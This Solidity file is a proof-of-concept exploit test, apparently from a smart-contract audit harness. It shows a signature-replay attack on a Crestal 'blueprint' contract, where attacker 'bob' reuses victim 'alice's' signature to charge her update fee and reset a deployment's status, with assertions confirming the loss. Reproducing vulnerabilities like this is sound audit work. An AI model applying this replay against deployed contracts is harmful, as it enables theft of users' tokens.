// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_112_L14_r1 is ExhibitHarness {
    address private alice;
    address private bob;
    bytes32 private proj;
    bytes32 private req;
    string private constant CONFIG = "config-v1";
    string private constant SERVER = "app.crestal.network";
    uint256 private constant UPDATE_COST = 100e18;

    function exploit() internal override {
        alice = vm.addr(0xA11CE);
        bob = address(0xB0B);
        proj = keccak256("l14-project");

        _configurePayment();
        _fundAlice();

        (bytes memory sig, ) = generateSignature(proj, CONFIG, SERVER);
        _createAgent(sig);
        _workerFlow();

        assertEq(_statusOf(req), 5, "not GeneratedProof before replay");

        _victim(alice);
        _attacker(bob);
        _protocol(address(blueprint));

        uint256 beforeBal = mockToken.balanceOf(alice);
        _replay(sig);

        assertEq(mockToken.balanceOf(alice), beforeBal - UPDATE_COST, "victim did not lose tokens");
        assertEq(_statusOf(req), 2, "status not reset to Pickup");

        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);
    }

    function _configurePayment() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 0);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), UPDATE_COST);
    }

    function _fundAlice() private {
        mockToken.mint(alice, UPDATE_COST);
        vm.prank(alice);
        mockToken.approve(address(blueprint), UPDATE_COST);
    }

    function _createAgent(bytes memory sig) private {
        vm.prank(alice);
        req = blueprint.createAgentWithTokenWithSig(
            proj, CONFIG, address(0), SERVER, address(mockToken), sig
        );
    }

    function _workerFlow() private {
        vm.prank(workerAddress);
        blueprint.submitDeploymentRequest(proj, req);
        vm.prank(workerAddress);
        blueprint.submitProofOfDeployment(proj, req, "proof-v1");
    }

    function _replay(bytes memory sig) private {
        vm.prank(bob);
        blueprint.updateWorkerDeploymentConfigWithSig(
            address(mockToken), proj, req, CONFIG, sig
        );
    }

    function _statusOf(bytes32 requestID) private view returns (uint8) {
        (bool ok, bytes memory data) = address(blueprint).staticcall(
            abi.encodeWithSignature("requestDeploymentStatus(bytes32)", requestID)
        );
        require(ok, "status call failed");
        (uint8 st, ) = abi.decode(data, (uint8, address));
        return st;
    }
}
